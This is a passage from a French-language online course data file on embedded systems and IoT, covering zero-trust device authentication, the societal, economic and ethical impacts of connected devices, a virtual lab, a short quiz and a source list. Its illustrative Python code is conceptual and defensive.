        if not self.certificate_authority.verify_certificate(device_certificate):
            return {"status": "denied", "reason": "Invalid certificate"}
        
        # 2. Attestation de l'état sécuritaire
        if not self.verify_device_attestation(device_attestation):
            return {"status": "denied", "reason": "Device integrity compromised"}
        
        # 3. Vérification conformité sécurité
        security_posture = self.assess_security_posture(device_certificate.device_id)
        
        if security_posture['risk_level'] > 7:  # Échelle 1-10
            return {"status": "quarantine", "reason": "High risk device"}
        
        # 4. Attribution accès minimal
        access_token = self.generate_limited_access_token(
            device_certificate.device_id,
            security_posture
        )
        
        return {
            "status": "authenticated",
            "access_token": access_token,
            "permissions": self.calculate_device_permissions(security_posture)
        }
    
    def continuous_trust_evaluation(self, device_id):
        """Évaluation continue de confiance"""
        trust_factors = {
            'behavioral_analysis': self.analyze_device_behavior(device_id),
            'network_traffic': self.analyze_network_patterns(device_id),
            'update_status': self.check_security_updates(device_id),
            'anomaly_detection': self.detect_anomalies(device_id),
            'peer_reputation': self.check_peer_reputation(device_id)
        }
        
        # Calcul score de confiance composite
        trust_score = self.calculate_trust_score(trust_factors)
        
        # Ajustement permissions dynamique
        if trust_score < 0.6:  # Seuil critique
            self.reduce_device_permissions(device_id)
            self.trigger_security_investigation(device_id)
        elif trust_score > 0.8:  # Confiance élevée
            self.potentially_expand_permissions(device_id)
        
        return {
            'device_id': device_id,
            'trust_score': trust_score,
            'trust_factors': trust_factors,
            'recommended_action': self.recommend_action(trust_score)
        }
\`\`\`

Cette analyse complète de la sécurité IoT révèle l'ampleur des défis sécuritaires posés par la prolifération des objets connectés et l'importance cruciale d'une approche sécuritaire dès la conception.
      `,
      image: 'https://images.unsplash.com/photo-1550751827-4bd374c3f58b?w=800',
      imageSource: 'Photo par FLY:D sur Unsplash'
    },
    {
      id: 'impact-societal',
      title: 'Impact sociétal et enjeux éthiques',
      type: 'text',
      content: `## Transformation de la société par l'informatique embarquée

### Impact sur les modes de vie

#### Domotique et habitat intelligent

**Évolution du logement :**
L'informatique embarquée transforme nos habitations en écosystèmes intelligents et connectés.

**Confort et automatisation :**
\`\`\`python
class SmartHomeLifestyle:
    def __init__(self):
        self.morning_routine = {
            '06:30': ['gradual_light_increase', 'coffee_preparation'],
            '07:00': ['temperature_adjustment', 'news_briefing'],
            '07:30': ['traffic_update', 'schedule_reminder']
        }
        self.adaptive_preferences = AdaptiveLearning()
        
    def analyze_lifestyle_impact(self):
        """Analyse impact sur mode de vie"""
        benefits = {
            'time_savings': {
                'automatic_tasks': 45,  # minutes/jour
                'optimized_routines': 20,
                'remote_control': 15
            },
            'energy_efficiency': {
                'heating_optimization': 25,  # % économie
                'lighting_automation': 15,
                'appliance_scheduling': 10
            },
            'security_enhancement': {
                'intrusion_detection': True,
                'fire_safety': True,
                'health_monitoring': True
            }
        }
        
        concerns = {
            'privacy_risks': {
                'behavior_tracking': 'high',
                'voice_recording': 'medium',
                'location_monitoring': 'high'
            },
            'dependency': {
                'technical_failures': 'service_disruption',
                'internet_outage': 'limited_functionality',
                'vendor_discontinuation': 'obsolescence'
            },
            'digital_divide': {
                'cost_barrier': 'excludes_low_income',
                'technical_literacy': 'elderly_disadvantaged',
                'maintenance_complexity': 'requires_expertise'
            }
        }
        
        return {'benefits': benefits, 'concerns': concerns}
\`\`\`

**Transformation des relations sociales :**
- **Isolement numérique** : Moins d'interactions humaines directes
- **Nouvelles formes de sociabilité** : Communautés virtuelles d'utilisateurs
- **Génération tech-native** : Enfants grandissant avec IA domestique
- **Fracture intergénérationnelle** : Adaptation différentielle aux nouvelles technologies

#### Santé connectée et médecine personnalisée

**Quantified Self et automesure :**
\`\`\`python
class HealthQuantification:
    def __init__(self, user_profile):
        self.user = user_profile
        self.wearable_devices = ['smartwatch', 'fitness_tracker', 'smart_scale']
        self.health_metrics = HealthMetricsCollector()
        
    def continuous_health_monitoring(self):
        """Surveillance santé continue"""
        daily_data = {
            'steps': 8547,
            'heart_rate_avg': 72,
            'sleep_hours': 7.2,
            'calories_burned': 2156,
            'stress_level': 3.2,  # échelle 1-10
            'blood_oxygen': 98
        }
        
        # Analyse tendances long terme
        trends = self.analyze_health_trends(daily_data)
        
        # Détection anomalies précoces
        anomalies = self.detect_health_anomalies(daily_data)
        
        # Recommandations personnalisées
        recommendations = self.generate_health_recommendations(trends, anomalies)
        
        return {
            'current_status': daily_data,
            'health_trends': trends,
            'anomalies_detected': anomalies,
            'personalized_advice': recommendations
        }
    
    def societal_health_impact(self):
        """Impact sociétal santé connectée"""
        positive_impacts = {
            'prevention': 'Détection précoce maladies chroniques',
            'autonomie': 'Vieillissement à domicile facilité',
            'personnalisation': 'Traitements adaptés profil génétique',
            'recherche': 'Données massives pour recherche médicale'
        }
        
        negative_impacts = {
            'hypochondrie_numérique': 'Anxiété excessive mesures santé',
            'discrimination': 'Exclusion assurance basée données',
            'inégalités': 'Accès limité populations précaires',
            'dépendance_technologique': 'Perte autonomie décisionnelle'
        }
        
        return {'positive': positive_impacts, 'negative': negative_impacts}
\`\`\`

### Enjeux économiques et emploi

#### Automatisation et transformation du travail

**Industrie 4.0 et emploi :**
\`\`\`python
class Industry4Impact:
    def __init__(self):
        self.automation_sectors = [
            'manufacturing', 'logistics', 'agriculture', 'services'
        ]
        self.job_transformation_model = JobTransformationAnalyzer()
        
    def analyze_employment_impact(self):
        """Analyse impact automatisation sur emploi"""
        
        jobs_at_risk = {
            'high_risk': {  # >70% probabilité automatisation
                'assembly_workers': 2.3e6,  # emplois France
                'data_entry_clerks': 0.8e6,
                'cashiers': 0.6e6,
                'truck_drivers': 0.4e6
            },
            'medium_risk': {  # 30-70% probabilité
                'accountants': 0.7e6,
                'technical_writers': 0.2e6,
                'quality_inspectors': 0.3e6
            },
            'low_risk': {  # <30% probabilité
                'teachers': 1.2e6,
                'healthcare_workers': 2.1e6,
                'creative_professionals': 0.9e6,
                'social_workers': 0.5e6
            }
        }
        
        new_job_categories = {
            'technical': [
                'IoT system architects',
                'Edge computing specialists', 
                'AI trainers',
                'Cybersecurity analysts'
            ],
            'human_centric': [
                'Digital wellness coaches',
                'Human-robot interaction designers',
                'Algorithmic auditors',
                'Technology ethicists'
            ],
            'hybrid': [
                'Augmented reality technicians',
                'Smart city planners',
                'Precision agriculture specialists'
            ]
        }
        
        return {
            'jobs_at_risk': jobs_at_risk,
            'emerging_jobs': new_job_categories,
            'transition_challenges': self.identify_transition_challenges()
        }
    
    def calculate_economic_disruption(self):
        """Calcul disruption économique"""
        automation_benefits = {
            'productivity_gains': 25,  # % increase
            'cost_reduction': 15,     # % decrease
            'quality_improvement': 30, # % fewer defects
            'safety_enhancement': 40   # % fewer accidents
        }
        
        social_costs = {
            'unemployment_benefits': 12e9,  # € annually
            'retraining_programs': 5e9,
            'social_unrest_cost': 'difficult_to_quantify',
            'inequality_increase': 'gini_coefficient_rise'
        }
        
        return {
            'economic_benefits': automation_benefits,
            'social_costs': social_costs,
            'net_impact': self.calculate_net_economic_impact()
        }
\`\`\`

#### Nouveaux modèles économiques

**Économie de la donnée et des plateformes :**
\`\`\`python
class IoTEconomicModels:
    def __init__(self):
        self.data_monetization_strategies = [
            'subscription_services',
            'usage_based_pricing', 
            'data_brokerage',
            'predictive_analytics_as_service'
        ]
        
    def analyze_value_creation(self):
        """Analyse création valeur économique IoT"""
        
        # Modèles traditionnels vs IoT
        traditional_model = {
            'revenue_source': 'product_sales',
            'customer_relationship': 'transactional',
            'value_proposition': 'functional_features',
            'competitive_advantage': 'cost_or_differentiation'
        }
        
        iot_model = {
            'revenue_source': 'continuous_service_data',
            'customer_relationship': 'ongoing_engagement',
            'value_proposition': 'outcome_based_solutions',
            'competitive_advantage': 'network_effects_data'
        }
        
        # Exemples sectoriels
        sector_examples = {
            'automotive': {
                'traditional': 'Vente véhicule',
                'iot_enabled': 'Mobility-as-a-Service + données conduite',
                'value_multiplier': 3.2
            },
            'agriculture': {
                'traditional': 'Vente équipements',
                'iot_enabled': 'Precision farming services',
                'value_multiplier': 2.8
            },
            'healthcare': {
                'traditional': 'Vente dispositifs médicaux',
                'iot_enabled': 'Continuous monitoring + AI diagnosis',
                'value_multiplier': 4.1
            }
        }
        
        return {
            'model_comparison': (traditional_model, iot_model),
            'sector_transformations': sector_examples,
            'economic_implications': self.calculate_economic_implications()
        }
\`\`\`

### Questions éthiques et philosophiques

#### Autonomie et prise de décision

**Délégation décisionnelle aux machines :**
\`\`\`python
class EthicalDecisionFramework:
    def __init__(self):
        self.decision_types = [
            'safety_critical',    # Freinage automatique
            'comfort_optimization', # Thermostat intelligent
            'resource_allocation',  # Smart grid
            'social_interaction'   # Assistant vocal
        ]
        
    def analyze_ethical_implications(self, decision_scenario):
        """Analyse implications éthiques décisions automatisées"""
        
        autonomous_vehicle_dilemma = {
            'scenario': 'Véhicule autonome doit choisir entre sauver passager ou piéton',
            'ethical_frameworks': {
                'utilitarisme': 'Maximiser bien-être global (sauver le plus grand nombre)',
                'déontologie': 'Respecter règles absolues (ne pas tuer intentionnellement)',
                'éthique_vertu': 'Agir selon valeurs morales admises socialement',
                'éthique_soin': 'Prioriser relations et responsabilités contextuelles'
            },
            'programmation_challenges': {
                'quantification_vie_humaine': 'Impossible éthiquement',
                'biais_algorithmes': 'Discrimination selon âge, classe sociale',
                'responsabilité_légale': 'Qui est responsable décision machine?',
                'acceptabilité_sociale': 'Société accepte-t-elle machines tuent?'
            }
        }
        
        smart_home_privacy = {
            'scenario': 'Assistant vocal détecte violence conjugale',
            'ethical_dilemmas': {
                'intervention_automatique': 'Appeler police sans consentement?',
                'respect_vie_privée': 'Ignorer pour préserver intimité?',
                'responsabilité_fabricant': 'Obligation morale d\'intervenir?',
                'consentement_éclairé': 'Utilisateur conscient surveillance?'
            }
        }
        
        return {
            'autonomous_vehicles': autonomous_vehicle_dilemma,
            'smart_home': smart_home_privacy,
            'general_principles': self.establish_ethical_principles()
        }
    
    def establish_ethical_principles(self):
        """Principes éthiques pour informatique embarquée"""
        return {
            'transparence': 'Algorithmes décisionnels explicables',
            'accountability': 'Responsabilité humaine maintenue',
            'fairness': 'Absence discrimination algorithmique',
            'privacy': 'Protection données personnelles by design',
            'human_agency': 'Possibilité override humain',
            'beneficence': 'Conception pour bien-être humain',
            'autonomy': 'Respect libre arbitre individuel'
        }
\`\`\`

#### Surveillance et contrôle social

**Panoptique numérique :**
\`\`\`python
class DigitalSurveillanceSociety:
    def __init__(self):
        self.surveillance_layers = [
            'smart_cities_sensors',
            'personal_devices_tracking',
            'behavioral_analytics',
            'predictive_policing'
        ]
        
    def analyze_surveillance_state(self):
        """Analyse société de surveillance numérique"""
        
        china_social_credit = {
            'system_description': 'Score citoyen basé comportements surveillés',
            'data_sources': [
                'Caméras reconnaissance faciale',
                'Paiements numériques', 
                'Transport public',
                'Réseaux sociaux',
                'Historique judiciaire'
            ],
            'consequences': {
                'high_score': ['Accès services premium', 'Facilités crédit'],
                'low_score': ['Interdiction transport', 'Exclusion sociale']
            },
            'global_implications': 'Modèle exporté autres pays autoritaires'
        }
        
        western_surveillance = {
            'corporate_tracking': {
                'google': 'Localisation, recherches, emails, calendrier',
                'facebook': 'Relations sociales, comportements, émotions',
                'amazon': 'Achats, maison (Alexa), divertissement',
                'apple': 'Santé, finance, communication'
            },
            'government_programs': {
                'nsa_prism': 'Surveillance communications massives',
                'gchq_tempora': 'Interception trafic internet',
                'five_eyes': 'Partage renseignement 5 pays'
            },
            'normalization_process': 'Acceptation progressive au nom sécurité/commodité'
        }
        
        resistance_strategies = {
            'technical': ['VPN', 'Tor', 'Encryption', 'Privacy_tools'],
            'legal': ['RGPD', 'Class_actions', 'Privacy_advocates'],
            'social': ['Digital_detox', 'Alternative_platforms', 'Education'],
            'political': ['Regulation', 'Transparency_laws', 'Digital_rights']
        }
        
        return {
            'authoritarian_model': china_social_credit,
            'democratic_concerns': western_surveillance,
            'resistance_movements': resistance_strategies
        }
\`\`\`

### Vers une informatique embarquée responsable

#### Conception éthique (Ethics by Design)

**Framework développement responsable :**
\`\`\`python
class ResponsibleIoTDevelopment:
    def __init__(self):
        self.ethical_design_principles = EthicalDesignPrinciples()
        self.impact_assessment_tools = ImpactAssessmentTools()
        self.stakeholder_engagement = StakeholderEngagement()
        
    def ethical_design_process(self):
        """Processus conception éthique IoT"""
        
        design_phases = {
            'research_phase': {
                'stakeholder_mapping': 'Identifier toutes parties prenantes',
                'need_assessment': 'Besoins réels vs technologie-push',
                'risk_analysis': 'Impacts négatifs potentiels',
                'cultural_sensitivity': 'Adaptation contextes culturels'
            },
            'design_phase': {
                'privacy_by_design': 'Protection vie privée intégrée',
                'inclusive_design': 'Accessibilité universelle',
                'transparency': 'Fonctionnement compréhensible',
                'user_control': 'Autonomie utilisateur préservée'
            },
            'development_phase': {
                'security_first': 'Sécurité priorité absolue',
                'bias_testing': 'Tests discrimination algorithmique',
                'environmental_impact': 'Minimisation empreinte carbone',
                'open_standards': 'Interopérabilité et indépendance'
            },
            'deployment_phase': {
                'informed_consent': 'Consentement éclairé utilisateurs',
                'monitoring_systems': 'Surveillance impacts continus',
                'update_responsibility': 'Support sécurité long terme',
                'exit_strategy': 'Plan arrêt service/migration données'
            }
        }
        
        success_metrics = {
            'user_satisfaction': 'NPS score > 70',
            'security_incidents': '< 0.1% devices compromised',
            'privacy_complaints': '< 10 per million users',
            'accessibility_compliance': 'WCAG 2.1 AA compliance',
            'environmental_impact': 'Carbon neutral lifecycle'
        }
        
        return {
            'development_phases': design_phases,
            'success_criteria': success_metrics,
            'governance_framework': self.establish_governance()
        }
    
    def establish_governance(self):
        """Cadre gouvernance éthique"""
        return {
            'ethics_committee': 'Comité éthique multidisciplinaire',
            'regular_audits': 'Audits éthiques trimestriels',
            'whistleblower_protection': 'Protection lanceurs alerte',
            'public_transparency': 'Rapports impact publics annuels',
            'democratic_oversight': 'Contrôle démocratique développements'
        }
\`\`\`

#### Régulation et gouvernance

**Approches régulatoires mondiales :**
\`\`\`python
class GlobalIoTGovernance:
    def __init__(self):
        self.regulatory_approaches = {
            'european_union': 'Rights-based regulation (RGPD, AI Act)',
            'united_states': 'Sectoral self-regulation + litigation',
            'china': 'State-controlled development',
            'singapore': 'Innovation-friendly smart nation',
            'japan': 'Society 5.0 human-centric'
        }
        
    def analyze_regulatory_effectiveness(self):
        """Analyse efficacité approches régulatoires"""
        
        eu_approach = {
            'strengths': [
                'Protection forte droits fondamentaux',
                'Effet Bruxelles (adoption mondiale standards)',
                'Sanctions dissuasives',
                'Approche préventive'
            ],
            'weaknesses': [
                'Complexité réglementaire',
                'Ralentissement innovation',
                'Coûts conformité élevés',
                'Application inégale États membres'
            ],
            'key_regulations': {
                'RGPD': 'Protection données personnelles',
                'AI_Act': 'Régulation intelligence artificielle',
                'IoT_Cybersecurity_Act': 'Sécurité objets connectés',
                'Digital_Services_Act': 'Responsabilité plateformes'
            }
        }
        
        us_approach = {
            'strengths': [
                'Flexibilité innovation',
                'Adaptation rapide marché',
                'Leadership technologique',
                'Compétitivité économique'
            ],
            'weaknesses': [
                'Protection consommateur insuffisante',
                'Inégalités accès technologie',
                'Surveillance gouvernementale',
                'Pouvoir excessif Big Tech'
            ],
            'regulatory_tools': [
                'FTC consumer protection',
                'Sectoral privacy laws',
                'Antitrust enforcement',
                'Executive orders'
            ]
        }
        
        recommendations = {
            'global_cooperation': 'Standards internationaux harmonisés',
            'multi_stakeholder_governance': 'Participation société civile',
            'adaptive_regulation': 'Régulation évolutive technologie',
            'human_rights_focus': 'Droits humains prioritaires',
            'democratic_oversight': 'Contrôle démocratique développements'
        }
        
        return {
            'eu_model': eu_approach,
            'us_model': us_approach,
            'global_recommendations': recommendations
        }
\`\`\`

Cette analyse complète de l'impact sociétal montre que l'informatique embarquée ne se contente pas de transformer nos objets, mais révolutionne nos sociétés, posant des défis éthiques, économiques et politiques majeurs qui nécessitent une réflexion collective approfondie.
      `,
      image: 'https://images.unsplash.com/photo-1507003211169-0a1dd7228f2d?w=800',
      imageSource: 'Photo par Jesse Martini sur Unsplash'
    },
    {
      id: 'laboratoire-virtuel',
      title: 'Laboratoire Virtuel : Systèmes Embarqués IoT',
      type: 'simulator',
      content: `## Expérimentez avec des systèmes embarqués réels

Ce laboratoire virtuel vous permet de programmer et de tester des systèmes embarqués connectés dans un environnement sécurisé et interactif.

### Projets disponibles :

**1. Système de base** : Découvrez les fondamentaux avec un capteur de température et une LED. Idéal pour comprendre la boucle de contrôle élémentaire.

**2. Station météo IoT** : Créez une station complète avec capteurs multiples (température, humidité, pression, luminosité) et affichage LCD. Explorez la collecte et l'affichage de données environnementales.

**3. Système de sécurité** : Développez un système d'alarme avec détecteurs de mouvement et de bruit, alarme sonore et activation de caméra. Découvrez les systèmes temps réel critiques.

**4. Maison connectée** : Programmez un système domotique intelligent avec contrôle automatique de l'éclairage et des stores selon la présence et la luminosité. Explorez l'intelligence artificielle embarquée.

### Fonctionnalités du laboratoire :

- **Programmation Python** : Écrivez du code Python pour contrôler capteurs et actionneurs
- **Simulation temps réel** : Observez le comportement de votre système en temps réel
- **Gestion des connexions** : Simulez les défis de connectivité IoT (WiFi, déconnexions)
- **Mode automatique** : Testez la logique autonome de vos systèmes
- **Console de débogage** : Surveillez l'exécution et diagnostiquez les problèmes

### Objectifs pédagogiques :

- Comprendre la programmation de systèmes embarqués contraints
- Maîtriser l'interaction capteurs-actionneurs en temps réel  
- Découvrir les défis de l'IoT (connectivité, autonomie, fiabilité)
- Expérimenter avec des algorithmes de contrôle automatique
- Analyser l'impact des contraintes matérielles sur la programmation

Ce laboratoire vous donnera une expérience pratique des enjeux réels de l'informatique embarquée et de l'Internet des Objets.`,
      simulator: {
        type: 'embedded',
        title: 'Laboratoire Virtuel IoT',
        description: 'Programmez des systèmes embarqués avec capteurs et actionneurs simulés',
        initialConfig: {
          project: 'basic'
        }
      }
    }
  ],
  quiz: [
    {
      id: 'q1',
      question: 'Quelle est la principale différence entre l\'informatique classique et l\'informatique embarquée ?',
      options: [
        'L\'informatique embarquée est plus puissante',
        'L\'informatique embarquée est spécialisée pour une fonction précise avec des contraintes de ressources',
        'L\'informatique embarquée utilise des langages différents',
        'L\'informatique embarquée est plus récente'
      ],
      correctAnswer: 1,
      explanation: 'L\'informatique embarquée se caractérise par sa spécialisation pour une fonction dédiée, avec des contraintes fortes de ressources (mémoire, énergie, coût) contrairement à l\'informatique généraliste.'
    },
    {
      id: 'q2',
      question: 'Que signifie l\'acronyme IoT ?',
      options: [
        'Internet of Things (Internet des Objets)',
        'Integration of Technology',
        'Information on Time',
        'Interactive Online Tools'
      ],
      correctAnswer: 0,
      explanation: 'IoT signifie Internet of Things, soit Internet des Objets en français : l\'interconnexion d\'objets physiques via Internet pour collecter et échanger des données.'
    },
    {
      id: 'q3',
      question: 'Quel est le principal avantage des capteurs numériques par rapport aux capteurs analogiques ?',
      options: [
        'Ils sont moins chers',
        'Ils consomment moins d\'énergie',
        'Ils intègrent le traitement numérique et la communication directe',
        'Ils sont plus précis dans tous les cas'
      ],
      correctAnswer: 2,
      explanation: 'Les capteurs numériques intègrent directement le traitement du signal et les protocoles de communication, évitant les conversions analogique-numérique externes et simplifiant l\'intégration.'
    },
    {
      id: 'q4',
      question: 'Qu\'est-ce qui rend les objets connectés particulièrement vulnérables aux cyberattaques ?',
      options: [
        'Ils sont toujours connectés à Internet',
        'Les contraintes de coût et de ressources limitent les mesures de sécurité',
        'Ils utilisent des protocoles de communication non sécurisés',
        'Les utilisateurs ne savent pas les configurer'
      ],
      correctAnswer: 1,
      explanation: 'Les contraintes économiques et techniques des objets IoT (coût réduit, faible puissance, mémoire limitée) font que la sécurité est souvent sacrifiée, rendant ces appareils vulnérables.'
    },
    {
      id: 'q5',
      question: 'Qu\'est-ce que l\'edge computing dans le contexte de l\'IoT ?',
      options: [
        'Le traitement des données directement sur les objets connectés ou près d\'eux',
        'La connexion d\'objets en bordure de réseau',
        'L\'utilisation d\'algorithmes de pointe',
        'La protection des données sensibles'
      ],
      correctAnswer: 0,
      explanation: 'L\'edge computing consiste à traiter les données localement, sur l\'objet connecté ou sur une passerelle proche, plutôt que de tout envoyer vers le cloud, réduisant latence et trafic réseau.'
    },
    {
      id: 'q6',
      question: 'Quel est l\'objectif principal d\'un contrôleur PID en systèmes embarqués ?',
      options: [
        'Chiffrer les communications',
        'Réguler automatiquement un système pour maintenir une valeur cible',
        'Gérer la consommation d\'énergie',
        'Traiter les signaux numériques'
      ],
      correctAnswer: 1,
      explanation: 'Un contrôleur PID (Proportionnel-Intégral-Dérivé) est un algorithme de régulation qui ajuste automatiquement un système pour maintenir une valeur de consigne (température, vitesse, etc.).'
    },
    {
      id: 'q7',
      question: 'Quel est le principal enjeu éthique de l\'informatique embarquée dans les véhicules autonomes ?',
      options: [
        'La consommation d\'énergie',
        'Le coût de développement',
        'Les décisions morales automatisées en situation de danger',
        'La complexité technique'
      ],
      correctAnswer: 2,
      explanation: 'Le défi éthique majeur est la programmation de décisions morales automatisées, comme choisir entre sauver le passager ou un piéton en cas d\'accident inévitable - des choix traditionnellement humains.'
    }
  ],
  sources: [
    'Lee, E.A. (2002). Embedded Software. Advances in Computers, Volume 56.',
    'Kopetz, H. (2011). Real-Time Systems: Design Principles for Distributed Embedded Applications. Springer.',
    'Atzori, L., Iera, A., Morabito, G. (2010). The Internet of Things: A survey. Computer Networks, 54(15).',
    'Whitmore, A., Agarwal, A., Da Xu, L. (2015). The Internet of Things—A survey of topics and trends. Information Systems Frontiers.',
    'Roman, R., Zhou, J., Lopez, J. (2013). On the features and challenges of security and privacy in distributed internet of things. Computer Networks.',
    'Sicari, S., Rizzardi, A., Grieco, L.A., Coen-Porisini, A. (2015). Security, privacy and trust in Internet of Things. Computer Communications.',
    'Ziegeldorf, J.H., Morchon, O.G., Wehrle, K. (2014). Privacy in the Internet of Things: threats and challenges. Security and Communication Networks.',
    'Weber, R.H. (2010). Internet of Things–New security and privacy challenges. Computer Law & Security Review.',
    'Frey, C.B., Osborne, M.A. (2017). The future of employment: How susceptible are jobs to computerisation?. Technological Forecasting and Social Change.',
    'Jobin, A., Ienca, M., Vayena, E. (2019). The global landscape of AI ethics guidelines. Nature Machine Intelligence.',
    'European Commission. (2021). Proposal for a Regulation on Artificial Intelligence (AI Act).',
    'IEEE. (2019). Ethically Aligned Design: A Vision for Prioritizing Human Well-being with Autonomous and Intelligent Systems.'
  ]
};